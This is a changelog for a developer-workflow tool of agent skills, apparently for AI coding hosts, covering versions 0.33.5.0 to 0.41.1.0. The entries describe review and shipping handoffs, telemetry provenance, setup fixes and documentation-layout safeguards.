- **`/review-and-prep` reads a linked doc by the section the step names.** It no longer reads `docs/telemetry.md` and `docs/workflow-handoffs.md` from start to end when a step starts. The receipt still publishes the review default and each auto-chosen line so a caller can show them. Those lines do not authorize a stage or a merge.

## [0.41.1.0] - 2026-10-22

### Fixed

- **Reuse completed pregate runs across review and ship.** Wrap pregate once during review preparation and reuse its verified evidence in `/ship-and-land` when the candidate tree, policy source, and pins are unchanged. Avoid repeating identical full pregate runs across workflow boundaries while preserving mechanical preflight verification for the final release candidate.

## [0.41.0.0] - 2026-10-22

### Added

- **Continue from `/autoplan-lean` with one copyable `/implement` prompt.** The handoff includes the workspace, branch, approved scope, sealed plan and review-record hashes, verification context, and decisions for a fresh session. Plans without an explicit durable destination move out of temporary workspace storage, with a stop on conflicting content.

### Changed

- **Check the handoff against the sealed plan before implementation.** `seal` reports the plan's SHA-256 and byte count; `check --message` requires the complete handoff and verifies its plan path/hash, Tier, review-record path/hash, and Verify command. Old minimal handoff stubs must be regenerated using the current template. `/implement` checks supplied hashes and HEAD before starting. These checks validate the documented handoff format; they do not establish trust in arbitrary plan prose.

## [0.40.0.1] - 2026-10-22

### Added

- **You can read the installed planning and adoption qualification.** `docs/acceptance/planning.md` records what this operator run executed for `/roadmap` and `/project-spec`, which human checks the owner replaced with an adversarial technical review, and the evidence those results use. It does not award planning acceptance (O2) or treat unmeasured human usability as passed.

## [0.40.0.0] - 2026-10-21

### Added

- **`/autoplan-lean` keeps the reviewed plan small.** It runs the installed upstream CEO, design, DX and engineering review methods, keeps accepted decisions and one task list in the plan, and puts reviewer outputs, consensus tables and the audit trail in a hashed sidecar beside it. Each voice receives the plan proper, its criteria and earlier accepted settlements; prompt-size records contain byte counts and hashes rather than prompt content. Callers switch to the new skill name separately. HOLD SCOPE, automatic gate choices, repository-edit restrictions and the implementation handoff shape remain supported.
- **Review records survive retries and failed updates.** Phase reruns retain earlier attempts. Re-sealing validates inputs before publication and restores the prior sealed pair on a write failure, or identifies retained recovery bytes if restoration also fails. Newly written sidecars, archives and recovery copies are private; the scope command ignores checkout Bun configuration. These are local CLI guarantees, not crash-atomic or concurrent-writer guarantees.
- **Upstream criteria have recorded provenance and a bounded drift check.** Native criteria are compared exactly; outside checks confirm known paragraphs remain present but do not detect added requirements or prove full equivalence. Phase methodology is read from the installed skills instead of maintaining a full autoplan fork.
- **Savings remain unmeasured.** The baselines are a 129KB, 676-line plan with about 600 lines of review record, 22–26KB per-phase reviewer prompts, and 73.0M cached input tokens over a 2 h 15 min run. The first real run will be measured against them, including review depth and downstream plan reads. No saving is claimed until then; real host and failed-subagent checks remain scheduled for that run.

## [0.39.1.0] - 2026-10-21

### Fixed

- **`/implement` keeps exploration and test output out of the main session when the host supports subagents.** Focused subagents return compact code locations, conclusions and verification results; the main session retains the current task, decisions, edits and coverage checklist. After one full plan read, later reads target only the needed ranges. Long commands wait for a background completion notification, or run in the foreground when the host cannot wake the session; sleep and polling loops are forbidden. Missing or failing subagents fall back to local work. The coverage checklist, handoff, BUILT/ADAPTED/BLOCKED/DEFERRED reporting and leave-work-uncommitted rule are unchanged.
- **Measurement baseline:** mmm-factory Track 36A's implement stage (Sonnet 5.5 xhigh through Paseo, 2026-10-21) used 182 distinct API requests, 445K average context, 629K maximum context and 80.3M cache-read tokens. The first real `/implement` run after this release will be measured the same way, counting distinct API requests by message ID. No improvement is claimed until that measurement is recorded.

## [0.39.0.0] - 2026-10-21

### Changed

- **Claude Code outside reviews receive a bounded prompt.** `/review-and-prep` sends the selected diff, acceptance criteria, review instructions and relevant context excerpts. Its delta and repair-only policies now govern the outside prompt too. The challenge and structured review remain separate, including both calls on the first cycle for diffs of 200 or more lines, but share an identical cacheable prefix. Combining the voices remains a measured follow-up. Upstream gstack is unchanged; this is an extension wrapper override.
- **Completed outside calls can count despite malformed markers.** Conservative local parsing recovers completion without paying for the same review again, preserves finding severity, and records parse failures separately from transport failures. Unrecoverable output and missing context remain missing coverage. Private per-call records capture prompt-section byte sizes and reported cache usage without retaining prompt content.
- **Savings are not yet measured.** The baseline is a median $2.55 per call, 265K cache-write tokens, a 230K–330K token prompt, and at least 4 of 26 paid calls uncredited. The first real review after release will be measured against that baseline, including retained findings and credited calls. No saving is claimed until that measurement is complete; no acceptance checkpoint is awarded here.

## [0.38.0.0] - 2026-10-21

### Added

- **A review that hits its cycle cap can stop and continue later, instead of starting another full pass.** `/review-and-prep` keeps the pull request as a draft, records the stop, and prints a continuation prompt for a fresh session. That session chooses a repair-only review, a full review, or stop. An optional policy line can travel with the prompt. A hand run that omits it gets the choice as a question. Existing review gates and the three-cycle cap stay in force. Callers that only recognize the broad `Run /review-and-prep` prefix must use the H-E hold rules before they act on a continuation prompt. The existing H-B and H-C success markers are unchanged.

- **You can ask a later review to cover only the repair.** Delta scope is opt-in, through that policy or a direct request. The default is still a full review. A base merge, a scope change, rewritten history, or a dependency the review cannot see falls back to the full diff. The same opt-in can limit cycles 2 and 3, inside the cap, to the previous cycle's fixes, and it keeps the specialists that already found something. If the installed review instructions no longer match the expected anchors, that narrower path stays off and the full review runs.

- **Reviewer attempts can be joined to the harness log on this machine.** `/review-and-prep` and `/ship-and-land` may append one local `voices.jsonl` row per reviewer or outside attempt, with the host, the attempt, and the times the parent observed. The file is optional. It is never uploaded or quoted in a pull request. A missing or failed write does not change a review, a gate, or a handoff. No acceptance checkpoint is awarded. Proof that an installed agent follows a real continuation remains scheduled for the first run after this release.

## [0.37.0.0] - 2026-10-21

### Changed

- **A new local stage-run row names the workspace host and the gstack-extend install that wrote it.** The row is schema version 2. It records `paseo` or `conductor` only when exactly one of those launch markers is set, and it records that install's VERSION when the file is a three- or four-part release. A missing or unusable VERSION is null. Rows already on disk keep their original version, fields, and values. If a write fails and is retried, the retry appends that saved row unchanged, even when the markers or the install version have changed.

- **Use a reader that understands version 2 before you depend on these rows, including when you roll the writer back.** A reader that only knows version 1 reports a version 2 row as unsupported and leaves the line in the file. Do not delete, rewrite, or backfill the ledger. Recovery text names a fixed class and does not print the launch ID or a private path. `blocked` and `requested` are reserved on a valid version 2 row; this writer does not emit them, and a recorded host or model is not proof that a model was billed. No acceptance checkpoint is awarded. Installed host checks remain scheduled, not claimed.

## [0.36.18.0] - 2026-10-21

### Fixed

- **Passing arguments to a skill no longer rewrites that skill's shell.** Invoking any of the nine installed skills with arguments used to substitute positional parameters, `$ARGUMENTS`, and `${CLAUDE_*}` inside the skill before it ran, so helper checks and awk field reads saw the caller's words. Telemetry and install-root resolution, snooze levels, pause SHA checks, session archive moves, commit-trailer cleanup, and the no-deploy classifier now use names and awk expressions that substitution leaves alone. A skill file that still contains those placeholders fails the repository audit, including text in frontmatter.

## [0.36.17.0] - 2026-10-20

### Fixed

- **`/roadmap` keeps release rows out of Acceptance.** Missing version rows go only in `## Release history`, or in `## Version history` when that is the table this project uses, at their ordered place inside the table. `/roadmap` does not add, edit, or delete any `## Acceptance` section. If neither table can be identified, the step stops and writes nothing; add the heading or name the table, then retry that step once. A failed append stops before the next roadmap step and shows the diff. When `docs/PROGRESS.md` is missing, `/roadmap` creates it with one Version history row and no Acceptance section.

## [0.36.16.0] - 2026-10-20

### Added

- **Optional local workflow metrics for `/review-and-prep` and `/ship-and-land`.** One invocation can record which phases ran, were reused, waited, retried, or needed a correction, then print a summary. Missing times stay unknown rather than zero. Turn it off with `GSTACK_EXTEND_WORKFLOW_METRICS=off` (or `false`), or by turning provenance off. Records stay on this machine under `~/.gstack-extend` and are never uploaded. It does not change a review or release gate, trigger Greptile, or collect token usage. The row format is `docs/workflow-metrics.schema.json`. That schema is not a SPEC stable surface, and this release awards no acceptance checkpoint. The installed two-wrapper smoke is documented and still unverified until it is run.

## [0.36.15.0] - 2026-10-19

### Fixed

- **`/ship-and-land --no-land` now tells you how to finish.** The run still stops before merging, but it no longer ends on a bare status line. Its last lines name the PR, the full head SHA and everything landing will ask you to accept on that head, such as `NO_CHECKS` when no CI ran, an unconfirmed first-run setup, readiness warnings and any deployment the merge triggers. Then it asks: land it, or leave the PR open. To land, it prints the exact `/ship-and-land <PR URL>` command. That landing run rechecks the head and asks for each acceptance and the merge approval itself. With a blocker, the run names the repair instead of offering to land.
- **A reply to a stopped run is never a merge approval.** Replying "merge it" starts a new landing run, which asks its own questions on the head it finds. It does not carry over `--reviewed` or a prepared-review handoff unless you give them again. Any other request, such as fixing a blocker, starts a new run that still stops before landing. Merge approval now explicitly comes from the current run's own readiness report.

## [0.36.14.0] - 2026-10-19

### Fixed

- **Stopping before landing no longer confirms first-run deploy setup.** `/ship-and-land --no-land`, or any direct request to stop at the merge gate, still checks whether setup was confirmed. When the check says this is a first run or the configuration changed, the readiness report and receipt record `first-run setup unconfirmed (<token>): the landing run confirms it`. The run does not ask you to confirm setup and does not write the confirmation. A later landing run asks, and only your own answer there writes it. If the check fails, the run stops instead of treating the failure as a first run.

- **A documented "platform none" example no longer skips a real deploy.** Landing treats the project as having no deploy target only when the actual Deploy Configuration section sets Platform to `none` and every other deploy field to `none`. Text inside a fenced example does not count, and a missing or non-none target keeps the normal deploy questions. An observed deployment, one that is still expected, or a verification URL you supplied still takes the normal route.

## [0.36.13.0] - 2026-10-19

### Added

- **A caller can check a stage handoff against a published contract.** `docs/workflow-handoffs.md` (contract version 1) states what `/implement`, `/review-and-prep`, `/pair-review`, and `/ship-and-land` print at each boundary, which fields a caller may trust, and the one result it must take: advance a checked prepared review, relay text it cannot vouch for, hold for a person, or refuse. A blocked report, a moved revision, a missing receipt, and a bare success summary do not start the next stage and do not authorize a merge. The existing `Run /review-and-prep` and `review-and-prep/v1` prompts stay byte for byte, and the README links the contract. This release does not add a parser command. No acceptance checkpoint is awarded.

## [0.36.12.0] - 2026-10-18

### Fixed

- **`init --migrate --dry-run` now shows exactly what the real run will do.** Each canonical file is listed as `+ would create` or `~ would skip`, with the same reason the real run prints: it already exists, it is a dangling link, or it is a roadmap satellite next to an existing ROADMAP. The preview no longer claims it "would overwrite" files that `--migrate` never touches. The create line lost its alignment padding: `+ would create <path> (N lines)`.
- **Adding a git remote after init no longer splits a project in the registry.** Re-registration replaces any entry with the same path or the same slug, so one project keeps one entry. The summary shows a slug change as `slug: owner-demo (was: demo)`, in both the preview and the real run. A project that gained a remote still reads as onboarded, not partial.
- **`created_at` survives re-registration, and only re-registration.** `--migrate` keeps the earliest well-formed creation date of the entries it replaces. A fresh init stamps the current time, even when it replaces a stale entry at the same path or one with a colliding slug.
- **init never writes outside the project or through a broken link.** A dangling link at a canonical file is skipped and named as dangling. Anything init would create that lands outside the project, such as files under a `docs/` link to another folder, is refused before any write, in the preview and the real run alike. A `docs/` link that already holds every file still re-registers, and a link that stays inside the project is followed. A dangling ROADMAP link keeps the roadmap satellites skipped. Paths resolve to their on-disk spelling, and an exported `CDPATH` no longer redirects a relative project path. A directory that another process swaps for a link during the run is not covered.

### Changed

- **The init skill previews before it re-registers.** When you choose `--migrate`, the skill runs `--migrate --dry-run`, shows the slug line and the per-file plan, and asks before the real run. If init refuses to write outside the project, the skill explains why and asks you how to fix the path; it never moves or deletes your links, and a headless run stops as blocked.

## [0.36.11.0] - 2026-10-17

### Changed

- **Overlapping telemetry starts keep their own handoffs.** Concurrent starts of one skill in one checkout no longer overwrite each other. A finish without an explicit session id pairs by class: a resumable exact fingerprint match is oldest first, any other resumable start is newest first, then a non-resumable exact match, then an unknown fingerprint at most 24 hours old. An explicit `--session-id` still names that one run at any age and does not adopt a sibling. Legacy single-slot handoffs are still read; new starts do not replace them. Among indistinguishable starts, a finish can still land on the wrong one when completions arrive in a different order from that pairing. That residual stays unowned, and no acceptance checkpoint is awarded.

- **A repeated explicit finish no longer appends another row.** After the owed outputs are written, the finish stores a private completion marker and removes the handoff. A later explicit finish for that session, skill and root does nothing, including when the handoff is already gone or the state lock cannot be taken. Markers are kept for 30 days, and only a later start of the same root and skill prunes them. Start-less finishes do not read markers. Delete that session's marker to run the explicit finish again on purpose.

- **An uncertain logger completion checks the sink before it tries again.** If the logger times out, exits nonzero, or fails after it may have started, the retry reads at most the last 8 MiB of the skill-usage file. A matching `skill_run` for that session counts as done. If none is there, the logger runs again. A sink that cannot be read safely is left uncertain and is not delegated. A crash between the write and the save, a row outside that tail, or a swept pending row with the same session id can still duplicate or skip a completion.

### Added

- **A launcher can keep a local work-item key on the run.** Set `GSTACK_EXTEND_WORK_ITEM` before start to a value of 1 to 200 printable characters. Start saves it on that handoff and JSON-quotes it on the existing `GE_TELEMETRY:` line. A later explicit or resumable finish reuses the saved value: a valid flag wins, then the saved start value, then the finish environment. The key stays in local provenance and is not passed to the logger. The stage-runs row shape and schema version stay 1.

## [0.36.10.0] - 2026-10-16

### Changed

- **A task title counts as finished only with a checkmark or a whole uppercase completion word.** `SHIPPED`, `RETIRED`, `CUT`, and `DISCHARGED` count when the word is entirely uppercase and is not attached to a letter, digit, underscore, or backtick. Those characters do not separate a token. A checkmark counts anywhere in the title. Title case such as "Shipped", a fragment such as `_CUT_`, and the same letters inside backticks stay ordinary text, so they no longer drop the task out of the size count. An untagged title that still looks finished, such as "— Shipped", now fails SIZE because the tag is missing: add a checkmark, or rewrite the stamp as prose.
- **A tagged task that still contains one of those markers is not weighted, and the note says why.** The note names the first marker and the tier tag. To count the task, rewrite the marker as prose, or remove the token or wrap it in backticks and keep the tag. For a checkmark, remove the checkmark.
- **The Future index now says how many deferred items have no revisit trigger.** Select rows with `^- `, not by line position, because a count line was inserted. On this repository the index looks like this:

  Before:

  ```text
  FUTURE_INDEX: 42
  - ...
  ```

  After:

  ```text
  FUTURE_INDEX: 42
  FUTURE_TRIGGERS_MISSING: 25
  - ... — revisit: MISSING
  ```

  In that after output, 25 rows end with `revisit: MISSING`. Rows that already have a trigger keep it. `/roadmap` can append those missing triggers in a separate owner-selected batch. The batch only adds the trigger text; it does not promote, rewrite, or reorder an entry, and this release does not migrate the existing Future list.

## [0.36.9.0] - 2026-10-16

### Fixed

- **A repository with no git tags can complete its first roadmap audit.** The VERSION check used to fail when no local tag existed, so a new project was blocked before any planning work. It now warns, says no local git tags were found, and suggests `git tag v<current version>` when that version is valid. An invalid version still fails, and a tag that does not match the current version still fails. `/roadmap` counts the warning as an advisory, so an untagged project can finish with that concern listed instead of stopping on a failed VERSION section. The warning stays until the repository is tagged.

## [0.36.8.0] - 2026-10-12

### Added

- **A prepared code PR no longer re-runs what review already proved.** `/review-and-prep` now runs `/ship`'s pregate (repairing a missing test-lane mapping while it is still preparing), its test coverage audit and its documentation audit on the head it hands off, and records each result in the receipt. When `/ship-and-land` then sees a code PR whose prepared head is still the PR head, with an unmoved base and fresh evidence, it takes a release-only path: no test suite, coverage audit or documentation audit runs again, only the version, the CHANGELOG entry and the PR receipt change, and the receipt names every reused record. Anything else (a moved base, a commit after the prepared head, missing or mismatched evidence, or a request for a fresh review) keeps the full path unchanged.
- **A finding that needs any other change goes back to `/review-and-prep`.** On the release-only path, `/ship-and-land` never edits code, tests or docs. It stops before pushing, names the finding, restores only the unpushed release commits it made, and tells you how to continue. After a push it keeps the published history and names the release commits that remain.
- **`/ship-and-land --no-land` stops at the merge gate.** It reports the readiness state and waits; it never merges, enqueues or enables auto-merge. The receipt records the path taken and the wall time from the start of the run to the push and to the merge gate.

### Fixed

- **Commits made while shipping no longer carry co-author trailers.** After each step that commits, and before every push, `/ship-and-land` checks the commits this run created and re-hashes any that carry a `Co-authored-by` line, keeping each tree, author, committer and second parent. Published base history is never rewritten, signed commits are never re-signed (the check stops instead), and the branch moves only if it has not changed since the check began.

The roughly 15-minute target for a prepared no-CI code PR is not measured yet; the first eligible release on an installed copy records its real time to the merge gate. No acceptance checkpoint is awarded.

## [0.36.7.0] - 2026-10-12

### Fixed

- **Conductor Cursor runs stored in the SQLite layout now record their model and effort.** Current Conductor builds write some shards as an `index.db` SQLite file instead of the NDJSON files the 0.36.2.0 reader understood, so a native run could still finish with both fields null. The telemetry finish step now reads both recognized layouts, which are Conductor-internal and read best effort: NDJSON `agents.ndjson` and `runs.ndjson` shards, and SQLite `index.db` shards. Anything else stays unknown. The 0.36.2.0 note that Conductor runs record their model and effort held only for NDJSON shards. Rows written from a SQLite shard before this release keep their null values and are not rewritten. The SQLite read opens the file read-only, bounds every row count and value, and never reads session payloads, usage or results, so no private value reaches a row, the debug line or the sink. Fixtures and one user-run smoke against a live Conductor store prove the reader; the native Conductor check on an installed release is still pending, so no acceptance checkpoint is awarded.
- **A mixed, unrecognized or empty shard now reports `incomplete-evidence` instead of being skipped.** Its route is `unknown`, and the model and effort stay null. An empty or `agents/`-only directory used to be ignored; a store with one now counts as incomplete evidence. Under `GSTACK_EXTEND_TELEMETRY_DEBUG=1` the line names the cause (a changed layout, a locked or changed SQLite file, a table over the row cap, a missing `sqlite3` module or the five second capture budget), and `docs/telemetry.md` lists each cause with its safe action and a copyable smoke recipe for checking a live store before shipping a reader change.
- **A run certifies only when exactly one Conductor prompt overlaps the stage.** A stage that spans several prompts stays unknown (`ambiguous-candidates`) by design, so most interactive stages will still show null model and effort until that rule changes. The row schema, field order, source labels, reason tokens and finish flags are unchanged, and the Paseo, CLI and quota paths are untouched.

## [0.36.6.0] - 2026-10-11

### Fixed

- **`/pair-review done` no longer offers `/ship` on a draft that `/review-and-prep` paused for manual testing.** Before routing, it reads the PR once through `gh` and looks only for the running account's own review-and-prep markers. The newest marker decides, and a receipt does not clear an earlier pause while the PR is still a draft. A paused PR gets a copyable `/review-and-prep resume` handoff with no `/ship` or `/review` option. A closed paused PR asks what to do. A failed lookup names its reason and offers a retry instead of counting as "no pause". With no GitHub remote, no PR or no pause marker, the routing is unchanged. Pause/resume acceptance on the installed agents is still pending, so no acceptance checkpoint is awarded.
- **Starting a new `/pair-review` session now archives the old one safely.** The archive step resolves its own paths in a fresh shell, creates `archives/`, prints `ARCHIVED=<path>` on success, and refuses to run on a detached HEAD, over an existing or symlinked destination, or after a failed listing, `mkdir` or move. Before, it never created `archives/`, and on a detached HEAD it would have moved the whole project directory. Both "Start fresh" prompts and leftover files without a `session.yaml` use it.
- **Bugs that `/pair-review` parks for the roadmap carry valid source tags.** Both templates now spell out the seven characters a tag value must not contain instead of pointing to `docs/source-tag-contract.md`, which consumer repos don't have. Values come from the bug's `Noticed during:` field, the `pre-test` and item-only forms are included, and two false claims about Roadmap Group routing are gone.

## [0.36.5.0] - 2026-10-09

### Fixed

- **Setup installs skills on Linux again.** Since 0.18.14.0, `./setup` refused every skills directory on machines whose `stat` is GNU coreutils, which includes stock Linux distributions. The ownership check captured file-system details along with the owner uid, so the value never matched yours: auto mode skipped every host and exited 1, and `--host` stopped with an "owned by uid" error. The check now asks GNU `stat -c` first and falls back to BSD `stat -f`, so macOS behaves as before. Directories owned by someone else, world-writable ones and ones outside your home are still refused. If setup skipped your hosts, run `./setup --host auto` again.
- **The test suite runs on Linux.** Tests that isolate PATH no longer detect a host CLI installed in `/usr/bin`, the GNU-stat identity test uses the system `stat` when it is already GNU, the bash 3.2 check runs only where `/bin/bash` is 3.2, and the precomposed-Unicode layout test no longer depends on a normalization-insensitive disk. A change to the install-safety helper now selects its own unit tests.

## [0.36.4.0] - 2026-10-09

### Added

- **An upgrade says when a skill copy was left in place.** After setup skips a host or keeps a regular Claude skill file instead of replacing it, `update-check` prints one `INSTALL_WARN` line for that fact on later runs. The line stays on stdout after the version result, including when the version check is cached, snoozed, or offline. Setting `update_check=false` stays quiet and keeps the record. The install guide now shows how to repair a preserved copy, a retired copy, a file you customized, or a separate host directory, and what to do when that record cannot be saved. The upgrade skill repeats the warning outside the shared upgrade flow. The install protocol is unchanged, and no acceptance checkpoint is awarded.

## [0.36.3.1] - 2026-10-09

### Changed

- **The roadmap now schedules a reader for Conductor's SQLite Cursor store.** Current Conductor builds write shards the shipped NDJSON reader skips, so a native run can still finish with no model or effort. Track 23G is that follow-up: read the SQLite layout, keep the NDJSON path for older shards, and treat an unrecognized layout as incomplete evidence. Group 23 is in progress. Tracks 23A and 23B are recorded as already shipped. A possible Cursor cwd mis-attribution stays deferred until that mapping changes or a real transcript is misattributed. No acceptance checkpoint is awarded.

## [0.36.3.0] - 2026-10-09

### Fixed

- **`/roadmap` stops scheduling defects nobody has observed in real use.** On every substantive run it prunes unobserved defect claims from incoming items, leftover plan work and Future, unless their worst realistic outcome is both irreversible and consequential: unrecoverable data loss, exposed secrets or private content, or an outward action that cannot be retracted. A constructed repro alone does not count as manifestation; a normal supported path that always triggers the defect does. Killed claims get no Future entry, revisit trigger or reproduction assignment. Source tags, including KEEP, do not bypass the gate; capability work, acceptance obligations and approved scope retain their existing rules. Before pruning Future, it reads the complete relevant bullet and evidence so an abbreviated index cannot hide an observed defect.

## [0.36.2.0] - 2026-10-08

### Fixed

- **Conductor Cursor runs now record the model and effort they used.** The telemetry finish step reads the store shape Conductor writes (epoch-millisecond run times and a list of `{id, value}` model parameters), picks the one run that overlaps the stage, and records its model and effort. Before, both stayed null for every Conductor run because the reader only understood ISO timestamps and dict parameters. A model or effort the store does not name stays unknown. Fixtures prove the reader; the native Conductor check on an installed release is still pending, so O4 acceptance is not awarded.
- **Unclear store evidence now reports `unknown` instead of a guessed route.** Conductor Cursor provenance now accepts epoch-ms and list metadata and requires valid, unambiguous run bounds. Rows previously attributed from invalid or ambiguous store evidence may report `unknown`: no run with usable times, two runs that both fit the stage, an oversized or unreadable shard, or a last line still being written. In those cases model and effort stay null and a fixed reason prints under `GSTACK_EXTEND_TELEMETRY_DEBUG=1`. A malformed run beside exactly one valid run does not block it, and a debug reason names the neighbor. Old rows are not rewritten, and a `conductor` route from 0.36.1.0 or earlier is not proof of a correct window. This release is the bound for the repaired reader; earlier or unknown producer rows stay uncertified.
- **An explicit `cursor-agent` entrypoint no longer takes model or effort from a matching store record.** Those fields stay null unless finish flags supply them, so a CLI row cannot borrow a Conductor run. The row schema, field order, source labels and finish flags are unchanged.

### Added

- **A copyable recipe prints the provenance of one known session.** `docs/telemetry.md` shows how to list a session's stage, start time, agent, route, model, effort, schema and producer version with their source labels from the local ledger, without printing raw SDK records or other sessions' rows.

## [0.36.1.0] - 2026-10-08

### Fixed

- **The quota suite runs from a dot-directory checkout.** The Cursor identity check built its project slug from the checkout path one character at a time, so a path such as a Paseo worktree failed with `KeyError: 'cwd'`. It now checks independent path profiles against the documented run-collapsing mapping. Production slug behavior is unchanged.

## [0.36.0.1] - 2026-10-08

### Changed

- **The project now says who it is for and what 1.0 requires.** `docs/SPEC.md` records the selected target (public release 1.0.0), the audience ceiling, five acceptance outcomes (install and recover, plan, run the workflow on either host, hand stages to an external orchestrator, keep a stable release promise), the accepted limitations and a release policy. The current stage is public beta, recorded as a baseline in `docs/PROGRESS.md`. All five outcomes are still pending, no acceptance checkpoint is awarded and the four-part version format is unchanged.
- **The roadmap is 14 Tracks in Groups 23–27 that serve those outcomes.** Paseo and Conductor have equal priority, and finishing code stays separate from accepting it on an installed host. The Tracks start with a working first audit and upgrade path and a quota suite that runs under Paseo paths, then stabilize run identity and external stage handoffs, and end with a verified three-part release transition and a complete workflow qualified on each host. Deferred work keeps its revisit trigger in `docs/roadmap-future.md`, shipped Track receipts moved to `docs/roadmap-shipped.md`, and the 2026-05 test-migration re-plan is archived as history.
- **Agents read the spec before planning, reviewing or releasing.** `CLAUDE.md` points those decisions at the spec, ties review findings to its target and says release levels follow its policy rather than line counts. The README gains a short product-direction section.

## [0.36.0.0] - 2026-10-07

### Added

- **`/project-spec` records who a project is for and how far it has to go.** Run it on a new or existing project to write `docs/SPEC.md`: the intended users, a selected target (personal MVP-1, small alpha, public beta or public release), the audience ceiling, acceptance criteria, accepted limitations and a release policy for that project. On an existing project it archives the plans and specs the new spec replaces with superseded notices and redirects, and repairs links to them. It finishes through `/roadmap` with one combined approval and one documentation commit. Setup installs it on every host, the telemetry doctor knows it, and project init guidance now starts with it.
- **Tracks say what becomes possible, and Groups say what they deliver.** Track cards gain Outcome, Supports and Done-when lines, and each Group gains a delivery summary. Track-card parsing and packing are unchanged.
- **Deferred work keeps the condition for revisiting it.** A deferral carries an inline `**Revisit when:**` trigger, and `--future-index` now prints it. Filing deferrals to a GitHub backlog is opt-in, with checks for repository visibility, sensitive content, quoting, duplicates and partial failure.

### Changed

- **`/roadmap` schedules work against the target.** Every placement names the outcome or prerequisite it serves and its concrete user impact; severity or source alone no longer puts work on the plan. Planning-review findings tagged `defer=true` now go to a prompt instead of being kept or dropped automatically, in both the shell and TypeScript routers.
- **The release level follows the project's stage.** Before public beta the default is PATCH, and MINOR needs a selected checkpoint with a new entry under PROGRESS `## Acceptance`, measured from the last version commit on the base branch. Strict SemVer starts at public beta. `/ship-and-land`, `/review-and-prep` and `/implement` read the spec, and a branch that edits the spec is judged against the base branch's policy unless you approve the change.
- **The audit leaves the canonical product spec alone.** A `docs/SPEC.md` with an `## Authority` section is a project doc, never a source of scattered TODOs or a move candidate. A `docs/SPEC.md` of any other kind keeps the normal checks.

## [0.35.0.0] - 2026-10-06

### Added

- **Paseo worktrees are supported as host-managed workspaces.** `/implement`, `/review-and-prep`, and `/ship-and-land` leave branch and worktree lifecycle to Paseo, while `/pair-review`, `/full-review`, and `/roadmap` keep their documented state durable across workspace archival.

## [0.34.5.0] - 2026-10-06

### Added

- **A decision core answers "what next?" for a PR's Greptile review.** Give it the recorded state (draft or ready PR, run history, trigger and reservation markers, receipts, the repository's Greptile settings and the local review gates) and it returns exactly one action: trigger, wait, ask with the documented named options, continue with a named prerequisite, or ready-eligible. Each result carries a stable rule ID, a reason and the evidence it relied on. It reads no files or clock and sends nothing, so the caller supplies the data and performs any effect. Nothing calls it yet: `/review-and-prep` and `/ship-and-land` still follow their written rules, the core encodes those rules as they stood before 0.34.4.0 (the Greptile configuration repair changes are not modeled yet), and the input contract is internal version 1, not a stable interface.
- **It never recommends a second Greptile run.** Every run counts, whoever started it and however it ended, and a submission that was accepted but is not visible yet, or whose outcome is unknown, still counts. A crash between reserving and triggering, two sessions racing on both trigger routes, a late run after the ten-minute fallback, a rewritten history on a shallow clone and an older receipt all resolve without a second trigger recommendation. Unknown, failed, incomplete and stale evidence stay distinct from a known-empty history, and the ten-minute wait ends at exactly 600,000 ms on a clock the caller supplies.
- **A 408-test suite pins every documented exit.** Table-driven scenarios cover each rule family and named choice, the six synthetic recorded histories above, malformed and mixed-unit input, frozen inputs, shuffled record order, and checks that an early or invalid answer cannot become valid when a paused session resumes. `bun test tests/greptile-lifecycle.test.ts -t "crash between reservation"` runs the documented first example.

## [0.34.4.0] - 2026-10-06

### Fixed

- **Greptile configuration repairs preserve your settings in one file.** `/review-and-prep` and `/ship-and-land` propose renaming or consolidating legacy `.greptile.json` settings, keep labels and other filters, and show conflicting values before approval. The proposal also replaces legacy trigger keys and explains when previously ignored settings will become active.
- **An approved Greptile repair no longer gets stuck on repeated research or permission questions.** The workflows reuse verified approval even before a draft PR exists and use the PR's source-branch configuration, so valid `"autoReview": []` does not require a separate base-branch change. Routine checks use the documented contract; unexpected settings or contradictory runs get one bounded lookup and a concrete repair question.

## [0.34.2.0] - 2026-10-04

### Added

- **Updates report when a host install may still be stale.** Setup names hosts it skipped, even in quiet mode or when a later step fails. The refreshed upgrade skill distinguishes a successful checkout update from host installs it left untouched, and gives recovery steps.
- **Shared-directory migration guidance explains how to refresh old generated copies safely.** It covers reviewing and backing up files, restoring Claude's source links, and separating Codex or OpenCode skills directories when needed.

### Changed

- **Setup protects skills and shared command links across hosts.** Codex and OpenCode skip directories they share with another host instead of replacing Claude's links; Claude preserves existing files. Generated copies keep authored shell paths and are replaced atomically, while uninstall keeps this checkout's command links until no host install still uses it.

## [0.34.0.0] - 2026-10-02

### Added

- **`bin/layout-scaffold` fixes a project's documentation layout instead of leaving every move to prose.** `plan` lists the canonical directories to create and the audit's misplaced-document moves in a fixed order, then prints a plan ID. `apply --plan-id <ID>` recomputes the plan and answers `STATUS: stale` if anything changed since you confirmed it, so you only ever apply what you were shown. `--scaffold-only` creates just the directories, and `--exclude <path>` leaves one move out. The `/roadmap` and init callers are not wired to it yet.
- **Every refusal happens before the first write.** The helper checks the whole batch first. It refuses a missing, empty or home-directory root, a bare or untrusted Git repository, a source that is a link, a destination that already exists, and anything inside Git's own directories or a submodule. A directory or untracked move that resolves outside the project needs `--authorize-external` for that exact resolved target, and a tracked move through a link is never allowed. Each refusal names the cause, says nothing was written and gives the next safe step.
- **A half-finished apply says so.** The helper stops at the first failure, reports `STATUS: partial` with what it did and did not do, never overwrites an existing file and leaves the source alone when a copy fails. After a clean apply it checks the layout again, and running `plan` after a partial apply shows only the work that remains.
- **A 183-test suite locks the helper's contract.** It drives the real launcher against Git and plain-directory projects, hostile repositories (a `bunfig.toml` preload, a planted `git`, an inherited `GIT_DIR`), injected filesystem failures, stale confirmations and a replayed plan ID, and it checks that the Bun floor named in `package.json`, the helper's constant and the launcher text agree.

### Changed

- **The roadmap commands start Bun with safer flags.** `roadmap-audit`, `roadmap-pack`, `roadmap-touches` and `roadmap-renumber` now run `bun --no-env-file --no-install --config=/dev/null`, so a project's `.env`, `bunfig.toml` or auto-install cannot change what they execute. These flags need **Bun 1.3.3 or newer**, and `package.json` now says so in `engines.bun`.
- **The layout checks can hand their suggested moves to a caller as data.** The location and document-type checks keep the same printed text and snapshots, and a directory the scan cannot read is now reported to callers that ask instead of being skipped silently.

## [0.33.5.0] - 2026-10-02

### Changed

